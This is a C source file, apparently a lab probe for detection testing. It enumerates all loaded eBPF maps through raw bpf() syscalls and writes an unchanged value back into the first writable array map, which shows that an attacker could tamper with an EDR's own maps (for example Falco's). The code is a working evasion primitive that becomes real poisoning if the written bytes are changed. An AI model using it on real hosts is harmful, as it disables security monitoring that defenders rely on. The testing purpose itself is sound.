// EBPF-01 / EBPF-02 — BPF map enumeration + poison capability (lab probe)
// Demonstrates the eBPF-map-tampering primitive against whatever BPF maps are
// loaded on the host (on a Falco Modern BPF box, Falco's own maps). Using the
// raw bpf(2) syscall (no libbpf): enumerates every loaded map via
// BPF_MAP_GET_NEXT_ID, opens each with BPF_MAP_GET_FD_BY_ID, reads its info with
// BPF_OBJ_GET_INFO_BY_FD, then on the first writable ARRAY map it reads key 0 and
// writes the SAME bytes back (BPF_MAP_UPDATE_ELEM) — proving an attacker can
// modify EDR map state, while changing nothing (identical value = no-op).
// Exercises exactly the bpf() command sequence the technique is about.
// Needs CAP_BPF / root.
//
// Build: gcc -O2 -o /tmp/ebpf01 ebpf01_bpf_map_poison.c
// Run:   sudo -n /tmp/ebpf01 <canary>
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <linux/bpf.h>
#include <sys/syscall.h>

static int bpf(int cmd, union bpf_attr *attr) {
    return syscall(SYS_bpf, cmd, attr, sizeof(*attr));
}

int main(int argc, char **argv) {
    const char *canary = argc > 1 ? argv[1] : "nocanary";
    union bpf_attr attr;
    uint32_t id = 0;
    int seen = 0, writable_array = 0;
    char poisoned[64] = "none";

    while (1) {
        memset(&attr, 0, sizeof attr);
        attr.start_id = id;
        if (bpf(BPF_MAP_GET_NEXT_ID, &attr) != 0) break;   // no more maps
        id = attr.next_id;

        memset(&attr, 0, sizeof attr);
        attr.map_id = id;
        int fd = bpf(BPF_MAP_GET_FD_BY_ID, &attr);
        if (fd < 0) continue;
        seen++;

        struct bpf_map_info info; memset(&info, 0, sizeof info);
        memset(&attr, 0, sizeof attr);
        attr.info.bpf_fd = fd;
        attr.info.info_len = sizeof info;
        attr.info.info = (uint64_t)(unsigned long)&info;
        if (bpf(BPF_OBJ_GET_INFO_BY_FD, &attr) != 0) { close(fd); continue; }

        // Target: ARRAY (type 2), 4-byte key, small value — key 0 always exists.
        if (info.type == BPF_MAP_TYPE_ARRAY && info.key_size == 4 &&
            info.value_size <= 8 && !writable_array) {
            uint32_t k = 0; unsigned char val[8] = {0};
            memset(&attr, 0, sizeof attr);
            attr.map_fd = fd;
            attr.key = (uint64_t)(unsigned long)&k;
            attr.value = (uint64_t)(unsigned long)val;
            if (bpf(BPF_MAP_LOOKUP_ELEM, &attr) == 0) {
                // Write the SAME bytes back — proves update capability, changes nothing.
                memset(&attr, 0, sizeof attr);
                attr.map_fd = fd;
                attr.key = (uint64_t)(unsigned long)&k;
                attr.value = (uint64_t)(unsigned long)val;
                attr.flags = 0;  // BPF_ANY
                if (bpf(BPF_MAP_UPDATE_ELEM, &attr) == 0) {
                    writable_array = 1;
                    snprintf(poisoned, sizeof poisoned, "id=%u name=%.15s", info.id, info.name);
                }
            }
        }
        close(fd);
    }

    if (seen == 0) {
        fprintf(stderr, "no BPF maps visible (need CAP_BPF/root)\n");
        return 2;
    }
    printf("CANARY=xfp_%s EBPF-01/02 enumerated %d BPF maps; poison-write target: %s\n",
           canary, seen, poisoned);
    printf("xfp_%s bpf-map enumeration+update capability OK\n", canary);
    return 0;
}
